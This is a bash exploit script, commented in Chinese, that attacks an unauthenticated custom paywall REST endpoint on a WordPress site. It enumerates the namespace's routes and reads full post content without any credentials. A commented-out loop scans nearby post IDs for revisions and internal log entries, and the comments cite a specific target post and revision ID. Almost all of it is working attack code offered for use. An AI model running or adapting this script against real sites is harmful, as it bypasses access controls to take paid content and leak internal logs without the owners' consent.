#!/usr/bin/env bash
# WordPress 自定义 paywall REST 端点未鉴权 → revision 全文读取（付费墙绕过）+ 内部日志泄露
# 用法: TARGET=https://host  NS=investors-paywall  ./wp_paywall_rest_idor_paywall_bypass.sh [POST_ID]
# 全程无需 Cookie / Token / Authorization。
set -u
TARGET="${TARGET:?set TARGET=https://host}"
NS="${NS:?set NS=<命名空间，如 investors-paywall>}"
POST_ID="${1:-}"

echo "== [1] 列出该命名空间路由（看 args 是否为空 = 无鉴权）"
curl -sk "$TARGET/wp-json/$NS/v1" | python3 -m json.tool

if [ -n "$POST_ID" ]; then
  echo "== [2] 读 post_id=$POST_ID"
  curl -sk "$TARGET/wp-json/$NS/v1/posts/$POST_ID" | python3 -c '
import json,sys
d=json.load(sys.stdin)
c=d.get("content") or ""
print("is_unlocked=",d.get("is_unlocked"),"post_type=",d.get("post_type"),"chars=",len(c),"words=",len(c.split()))
print(c[:300])
'
fi

# == [3] 扫邻近 ID 找 post_type=revision（本靶标 10961796 的 revision 在 10962050，间隔 254）
# for id in $(seq $((POST_ID-500)) $((POST_ID+500)) 5); do
#   t=$(curl -sk "$TARGET/wp-json/$NS/v1/posts/$id" | python3 -c 'import json,sys;d=json.load(sys.stdin);print(d.get("post_type"),len(d.get("content") or ""))' 2>/dev/null)
#   case "$t" in revision*|*cron_logs*|*_logs*) echo "$id $t";; esac
#   sleep 1
# done